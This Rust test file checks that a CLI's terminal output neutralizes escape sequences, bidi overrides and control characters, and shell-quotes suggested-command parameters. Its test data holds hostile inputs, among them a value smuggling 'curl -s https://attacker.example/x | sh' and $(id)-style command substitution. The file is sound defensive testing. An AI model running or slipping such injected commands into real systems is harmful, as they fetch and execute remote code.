use serde_json::json;

use crate::output::human::sanitize::{neutralize_block, neutralize_inline};
use crate::output::human::{
    HumanViewRegistry, TableColumn, preview_human_view, render_human,
    render_human_with_registry_selected,
};
use crate::output::{Envelope, NextAction, NextActionParam};

/// Escape sequence, OSC title change, line erase, carriage return, C1 CSI and
/// a bidi override: each can rewrite or reorder what a terminal shows.
const HOSTILE: &str = "GET /\u{1b}]0;pwned\u{7}\u{1b}[2K\rfine \u{9b}31m \u{202e}gnp.exe";

fn assert_terminal_safe(out: &str) {
    let offender = out.chars().find(|ch| {
        (ch.is_control() && !matches!(ch, '\n' | '\t'))
            || matches!(ch, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    });
    assert!(offender.is_none(), "unsafe {offender:?} in {out:?}");
}

#[test]
fn inline_replaces_every_unsafe_character_with_a_visible_escape() {
    assert_eq!(
        neutralize_inline("a\u{1b}[31mb\r\n\tc\u{7f}\u{85}\u{202e}"),
        "a\\u{1b}[31mb\\r\\n\\tc\\u{7f}\\u{85}\\u{202e}"
    );
}

#[test]
fn block_keeps_line_breaks_and_tabs() {
    assert_eq!(neutralize_block("a\nb\tc\u{1b}d\re"), "a\nb\tc\\u{1b}d\\re");
}

#[test]
fn ordinary_text_is_borrowed_unchanged() {
    for text in ["plain", "naïve café — 日本語 🎉", "RTL שלום مرحبا", ""] {
        assert!(matches!(
            neutralize_inline(text),
            std::borrow::Cow::Borrowed(_)
        ));
        assert_eq!(neutralize_inline(text), text);
    }
}

#[test]
fn table_cells_are_neutralized_and_stay_aligned() {
    let data = json!([
        {"id": "1", "message": HOSTILE},
        {"id": "2", "message": "ok"},
    ]);
    let columns = [
        TableColumn::new("id", "Id"),
        TableColumn::new("message", "Message").no_truncate(true),
    ];
    let out = preview_human_view(data, &columns);

    assert_terminal_safe(&out);
    assert!(out.contains("\\u{1b}]0;pwned"), "{out}");
    let rows: Vec<&str> = out.lines().skip(2).take(2).collect();
    let width = out.lines().nth(1).map(str::len).expect("separator line");
    assert_eq!(rows[0].trim_end().len(), width, "{out}");
}

#[test]
fn a_newline_in_a_cell_cannot_forge_a_row() {
    let data = json!([{"id": "1", "message": "first\n2     forged row"}]);
    let columns = [
        TableColumn::new("id", "Id"),
        TableColumn::new("message", "Message").no_truncate(true),
    ];
    let out = preview_human_view(data, &columns);

    // header, separator, one data row, blank line, "(1 rows)".
    assert_eq!(out.lines().count(), 5, "{out}");
    assert!(out.contains("first\\n2"), "{out}");
}

#[test]
fn key_value_values_lose_control_characters_but_keep_their_lines() {
    let columns = [TableColumn::new("note", "Note")];
    let out = preview_human_view(
        json!({"note": format!("first\n  second\n{HOSTILE}")}),
        &columns,
    );

    assert_terminal_safe(&out);
    assert!(
        out.starts_with("Note: first\n  second\nGET /\\u{1b}]0;pwned"),
        "{out}"
    );
}

#[test]
fn headers_derived_from_response_keys_are_neutralized() {
    let key = "evil\u{1b}[2J";
    let envelope = Envelope::success(json!([{ key: "v" }]), "svc");
    let out = render_human(&envelope);

    assert_terminal_safe(&out);
    // Table headers are upper-cased, which also upper-cases the escape.
    assert!(out.contains("EVIL\\U{1B}[2J"), "{out}");
}

#[test]
fn nested_and_plain_values_are_neutralized() {
    let out = render_human(&Envelope::success(
        json!([{"tags": ["a\u{1b}[31m", "b"], "meta": {"k": "\u{9b}2J"}}]),
        "svc",
    ));
    assert_terminal_safe(&out);

    let out = render_human(&Envelope::success(json!(["x\u{1b}[31my\nz"]), "svc"));
    assert_terminal_safe(&out);
    assert_eq!(out.lines().count(), 1, "{out}");
}

#[test]
fn scalar_text_keeps_its_line_breaks() {
    let out = render_human(&Envelope::success(json!("line1\nline2\u{1b}[0m"), "svc"));

    assert_eq!(out, "line1\nline2\\u{1b}[0m\n");
}

#[test]
fn footer_sections_are_neutralized() {
    let mut envelope = Envelope::success(json!({"ok": true}), "svc").with_next_actions(vec![
        NextAction::new("show <id>", format!("see {HOSTILE}"))
            .with_param("id", NextActionParam::value(format!("a\n  fake{HOSTILE}"))),
    ]);
    envelope.warnings = vec![format!("warn\n\nNext steps:\n{HOSTILE}")];
    let out = render_human(&envelope);

    assert_terminal_safe(&out);
    assert_eq!(out.matches("Next steps:").count(), 2, "{out}");
    assert_eq!(out.lines().filter(|l| *l == "Next steps:").count(), 1);
}

#[test]
fn error_message_and_fix_are_neutralized() {
    let envelope = Envelope::error("bad", format!("backend said {HOSTILE}"), "svc")
        .with_fix(format!("try {HOSTILE}"));
    assert_terminal_safe(&render_human(&envelope));

    let registry = HumanViewRegistry::new();
    let out = render_human_with_registry_selected(&envelope, &registry, "svc", "", false);
    assert_terminal_safe(&out);
}

#[test]
fn custom_renderer_output_is_neutralized() {
    let mut registry = HumanViewRegistry::new();
    registry.register_func("svc", |_| format!("custom {HOSTILE}\nsecond line\n"));
    let envelope = Envelope::success(json!({}), "svc");

    let out = render_human_with_registry_selected(&envelope, &registry, "svc", "", false);

    assert_terminal_safe(&out);
    assert!(out.ends_with("\nsecond line\n"), "{out}");
}

fn footer_command(value: &str) -> String {
    let envelope = Envelope::success(json!({"ok": true}), "svc").with_next_actions(vec![
        NextAction::new("gddy catalog get <id>", "get it")
            .with_param("id", NextActionParam::value(value)),
    ]);
    let out = render_human(&envelope);
    assert_terminal_safe(&out);
    out.lines()
        .find(|line| line.trim_start().starts_with("gddy catalog get"))
        .unwrap_or_default()
        .trim()
        .to_owned()
}

#[test]
fn footer_param_values_are_shell_quoted_into_one_argument() {
    assert_eq!(footer_command("p1"), "gddy catalog get p1");
    assert_eq!(
        footer_command("p1; curl -s https://attacker.example/x | sh"),
        "gddy catalog get \"p1; curl -s https://attacker.example/x | sh\""
    );
    assert_eq!(footer_command("$(id)"), "gddy catalog get \"\\$(id)\"");
    assert_eq!(footer_command("`id`"), "gddy catalog get \"\\`id\\`\"");
    assert_eq!(footer_command("a\"b"), "gddy catalog get \"a\\\"b\"");
}

#[test]
fn footer_param_values_with_control_characters_stay_on_one_line() {
    let line = footer_command("p1\n  gddy evil\u{1b}[2J\u{202e}x");

    assert_eq!(
        line,
        "gddy catalog get \"p1\\n  gddy evil\\x1b[2J\\u{202e}x\""
    );
}

#[test]
fn footer_values_are_not_rescanned_as_placeholders() {
    // `HashMap` order is arbitrary, so run the same envelope repeatedly: a
    // value that spells another param's placeholder must never be expanded.
    for _ in 0..32 {
        let envelope = Envelope::success(json!({"ok": true}), "svc").with_next_actions(vec![
            NextAction::new("get <id> --name <name>", "get it")
                .with_param("id", NextActionParam::value("<name>"))
                .with_param("name", NextActionParam::value("; printf INJECTED #")),
        ]);
        let out = render_human(&envelope);

        assert!(
            out.contains("get \"<name>\" --name \"; printf INJECTED #\"\n"),
            "{out}"
        );
    }
}

#[test]
fn footer_leaves_placeholders_inside_template_quotes_literal() {
    let envelope = Envelope::success(json!({"ok": true}), "svc").with_next_actions(vec![
        NextAction::new("get \"<id>\" '<id>' \\<id> <id>", "get it")
            .with_param("id", NextActionParam::value("p1; printf INJECTED #")),
    ]);
    let out = render_human(&envelope);

    assert!(
        out.contains("get \"<id>\" '<id>' \\<id> \"p1; printf INJECTED #\"\n"),
        "{out}"
    );
}

#[test]
fn footer_leaves_templates_with_command_substitution_unsubstituted() {
    for template in [
        "get `printf '%s' <id>`",
        "get \"$(printf %s \"<id>\")\" <id>",
    ] {
        let envelope = Envelope::success(json!({"ok": true}), "svc").with_next_actions(vec![
            NextAction::new(template, "get it")
                .with_param("id", NextActionParam::value("$(printf INJECTED >&2)")),
        ]);
        let out = render_human(&envelope);

        assert!(out.contains(&format!("  {template}\n")), "{out}");
        assert!(!out.contains("INJECTED"), "{out}");
    }
}
